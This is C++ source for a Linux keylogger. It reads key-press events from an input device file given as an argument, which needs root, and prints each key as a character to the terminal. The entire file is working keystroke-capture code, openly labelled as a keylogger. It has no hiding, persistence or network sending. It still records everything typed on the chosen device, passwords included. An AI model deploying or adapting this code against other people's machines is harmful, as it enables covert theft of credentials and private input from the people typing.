/*This is an impleamentation of a linux key logger*/
#include <iostream>
#include <fcntl.h>//open function
#include <iterator>
#include <linux/input-event-codes.h>
#include <ostream>
#include <unistd.h>
#include <linux/input.h>

using namespace std;


int main(int argc, char *argv[]){
    if (argc < 2){
        cout<<"[ERROR] Minimum number of arguments not met!"<<endl;
        return -1;
    }
    cout<<"key logger running..."<<endl;
    int fileDescriptor = open(argv[1],O_RDONLY,0);
    if (fileDescriptor == -1){
        cout<<"[ERROR] error occured while trying to read from "<<argv[1]<<".\n Are you root?\n try: sudo "<<argv[0]<<" "<<argv[1]<<endl;
        return -1;
    }
    struct input_event ie;

    while(true){
        read(fileDescriptor, &ie, sizeof(ie));
        if(ie.type != EV_KEY){
            continue;
        }
        if (ie.value != 1){// Only process key presses (value = 1)
            continue;
        }

        if (ie.code >= KEY_1 && ie.code <= KEY_0) { 
            cout << ((ie.code - KEY_1 + 1) % 10);  // KEY_1=2, KEY_0=11
            flush(cout);
            continue;
        }
        flush(cout);
        switch (ie.code) {
            case KEY_Q: cout << "q";flush(cout); break;
            case KEY_W: cout << "w";flush(cout); break;
            case KEY_E: cout << "e";flush(cout); break;
            case KEY_R: cout << "r";flush(cout); break;
            case KEY_T: cout << "t";flush(cout); break;
            case KEY_Y: cout << "y";flush(cout); break;
            case KEY_U: cout << "u";flush(cout); break;
            case KEY_I: cout << "i";flush(cout); break;
            case KEY_O: cout << "o";flush(cout); break;
            case KEY_P: cout << "p";flush(cout); break;
            case KEY_A: cout << "a";flush(cout); break;
            case KEY_S: cout << "s";flush(cout); break;
            case KEY_D: cout << "d";flush(cout); break;
            case KEY_F: cout << "f";flush(cout); break;
            case KEY_G: cout << "g";flush(cout); break;
            case KEY_H: cout << "h";flush(cout); break;
            case KEY_J: cout << "j";flush(cout); break;
            case KEY_K: cout << "k";flush(cout); break;
            case KEY_L: cout << "l";flush(cout); break;
            case KEY_Z: cout << "z";flush(cout); break;
            case KEY_X: cout << "x";flush(cout); break;
            case KEY_C: cout << "c";flush(cout); break;
            case KEY_V: cout << "v";flush(cout); break;
            case KEY_B: cout << "b";flush(cout); break;
            case KEY_N: cout << "n";flush(cout); break;
            case KEY_M: cout << "m";flush(cout); break;
            
            // Special keys
            case KEY_SPACE: cout << " ";flush(cout); break;
            case KEY_ENTER: cout << "\n";flush(cout); break;
            case KEY_TAB: cout << "\t";flush(cout); break;
            case KEY_BACKSPACE: 
                cout << "\b \b";  // Simulate backspace
                flush(cout);
                break;
                
            // Punctuation and symbols
            case KEY_DOT: cout << ".";flush(cout); break;
            case KEY_COMMA: cout << ",";flush(cout); break;
            case KEY_SLASH: cout << "/";flush(cout); break;
            case KEY_SEMICOLON: cout << ";";flush(cout); break;
            case KEY_APOSTROPHE: cout << "'";flush(cout); break;
            case KEY_LEFTBRACE: cout << "[";flush(cout); break;
            case KEY_RIGHTBRACE: cout << "]";flush(cout); break;
            case KEY_BACKSLASH: cout << "\\";flush(cout); break;
            case KEY_MINUS: cout << "-";flush(cout); break;
            case KEY_EQUAL: cout << "=";flush(cout); break;
            case KEY_GRAVE: cout << "`";flush(cout); break;
            
            // Number pad
            case KEY_KP0: cout << "0";flush(cout); break;
            case KEY_KP1: cout << "1";flush(cout); break;
            case KEY_KP2: cout << "2";flush(cout); break;
            case KEY_KP3: cout << "3";flush(cout); break;
            case KEY_KP4: cout << "4";flush(cout); break;
            case KEY_KP5: cout << "5";flush(cout); break;
            case KEY_KP6: cout << "6";flush(cout); break;
            case KEY_KP7: cout << "7";flush(cout); break;
            case KEY_KP8: cout << "8";flush(cout); break;
            case KEY_KP9: cout << "9";flush(cout); break;
            case KEY_KPDOT: cout << ".";flush(cout); break;
            case KEY_KPPLUS: cout << "+";flush(cout); break;
            case KEY_KPMINUS: cout << "-";flush(cout); break;
            case KEY_KPASTERISK: cout << "*";flush(cout); break;
            case KEY_KPSLASH: cout << "/";flush(cout); break;
            case KEY_KPENTER: cout << "\n";flush(cout); break;
            
            // Function keys 
            case KEY_F1: cout << "[F1]";flush(cout); break;
            case KEY_F2: cout << "[F2]";flush(cout); break;
            case KEY_F3: cout << "[F3]";flush(cout); break;
            case KEY_F4: cout << "[F4]";flush(cout); break;
            case KEY_F5: cout << "[F5]";flush(cout); break;
            case KEY_F6: cout << "[F6]";flush(cout); break;
            case KEY_F7: cout << "[F7]";flush(cout); break;
            case KEY_F8: cout << "[F8]";flush(cout); break;
            case KEY_F9: cout << "[F9]";flush(cout); break;
            case KEY_F10: cout << "[F10]";flush(cout); break;
            case KEY_F11: cout << "[F11]";flush(cout); break;
            case KEY_F12: cout << "[F12]";flush(cout); break;
            
            // Arrow keys
            case KEY_UP: cout << "[UP]";flush(cout); break;
            case KEY_DOWN: cout << "[DOWN]";flush(cout); break;
            case KEY_LEFT: cout << "[LEFT]";flush(cout); break;
            case KEY_RIGHT: cout << "[RIGHT]";flush(cout); break;
            
            // Modifier keys 
            case KEY_LEFTSHIFT:
            case KEY_RIGHTSHIFT:
            case KEY_LEFTCTRL:
            case KEY_RIGHTCTRL:
            case KEY_LEFTALT:
            case KEY_RIGHTALT:
            case KEY_LEFTMETA:
            case KEY_RIGHTMETA:
                break;
            default:
                // Unhandled key code
                cout << "[UNK:" << ie.code << "]";flush(cout);
                break;
            flush(cout);
        }
    }
    close(fileDescriptor);
    return 0;
}